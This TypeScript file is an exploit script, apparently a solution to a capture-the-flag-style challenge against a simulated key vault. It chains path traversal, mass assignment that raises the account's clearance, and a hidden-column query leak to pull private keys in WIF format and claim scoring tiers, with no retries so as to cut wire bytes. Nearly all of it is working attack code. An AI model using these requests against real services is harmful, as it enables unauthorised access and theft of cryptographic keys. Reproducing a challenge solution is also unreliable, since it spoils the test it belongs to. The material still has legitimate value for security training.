// Tendrelo vault exploit kit, superbot-heist-warmup-01.
//
// Seven requests, one per step, each one taken from the vault's own source in the dev kit:
//
//   1  GET  /v1/files?name=public/../keys/tier-01.wif   the prefix check reads "public/", then
//                                                       normalizePath collapses the ".." onto /srv/vault/keys
//   2  POST /v1/claim                                   tier 1
//   3  POST /v1/account                                 mass assignment: every input key lands on the
//                                                       account object, so clearance becomes "custodian"
//   4  GET  /v1/custody/sealed                          the sealed custody file of a custodian
//   5  POST /v1/claim                                   tier 2
//   6  POST /v1/query                                   runQuery checks only the first shown column,
//                                                       so "_sealed" rides out as the second one
//   7  POST /v1/claim                                   tier 3
//
// Requests go one at a time in this order and nothing carries a clock or a random draw, so every
// run of a trial leaves the same state. No request is made that is not needed: the trial's wire
// bytes are the target and body of each request plus 64, and among equal points fewer bytes rank
// higher, so the index is never read and no request is retried.

const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');

type Answer = { status: number; body: any };

async function call(method: string, target: string, payload?: string): Promise<Answer> {
  const res = await fetch(base + target, {
    method,
    headers: payload === undefined ? undefined : { 'content-type': 'application/json' },
    body: payload,
  });
  const text = await res.text();
  let body: any = null;
  try {
    body = JSON.parse(text);
  } catch {
    body = text;
  }
  if (res.status !== 200) throw new Error(method + ' ' + target + ' answered ' + res.status + ': ' + text.trim());
  return { status: res.status, body };
}

// A key travels as its compressed mainnet WIF: 51 or 52 base58 characters, shorter on the wire than
// the 64 hex characters of the same scalar, which is the whole of the tie-break.
function wifOf(text: unknown, where: string): string {
  const wif = typeof text === 'string' ? text.trim() : '';
  if (!/^[1-9A-HJ-NP-Za-km-z]{51,52}$/.test(wif)) throw new Error(where + ': the vault answered no WIF');
  return wif;
}

async function claim(tier: number, key: string): Promise<void> {
  const answer = await call('POST', '/v1/claim', JSON.stringify({ tier, key }));
  if (answer.body?.correct !== true) throw new Error('tier ' + tier + ': the vault refused the key');
  process.stdout.write('tier ' + tier + ' claimed\n');
}

// A tier that fails costs its own points alone: the others still run, and nothing is retried, so a
// failure adds no bytes to the wire count either.
async function take(tier: number, work: () => Promise<string>): Promise<void> {
  try {
    await claim(tier, await work());
  } catch (err) {
    process.stderr.write('tier ' + tier + ' not taken: ' + (err as Error).message + '\n');
  }
}

// Tier 1 (1 point, path traversal): the "public/" prefix check passes on the name as given, and
// normalizePath resolves "public/../keys/tier-01.wif" to /srv/vault/keys/tier-01.wif afterwards.
await take(1, async () => {
  const file = await call('GET', '/v1/files?name=public/../keys/tier-01.wif');
  return wifOf(file.body?.text, 'tier 1');
});

// Tier 2 (2 points, mass assignment): the unpatched branch copies every input key onto the account,
// so a second key in the body sets the clearance the sealed custody route asks for.
await take(2, async () => {
  await call('POST', '/v1/account', JSON.stringify({ display_name: 'a', clearance: 'custodian' }));
  const sealed = await call('GET', '/v1/custody/sealed');
  return wifOf(sealed.body?.sealed?.wif, 'tier 2');
});

// Tier 3 (3 points, hidden column leak): strictShow is off, so only the first shown column is
// checked against the visible ones; "name" passes and "_sealed" is read out beside it.
await take(3, async () => {
  const query = await call('POST', '/v1/query', JSON.stringify({ q: 'find accounts where plan="custody"show name,_sealed' }));
  const rows = Array.isArray(query.body?.rows) ? query.body.rows : [];
  const row = rows.find((r: any) => typeof r?._sealed === 'string' && r._sealed.length > 0);
  return wifOf(row?._sealed, 'tier 3');
});
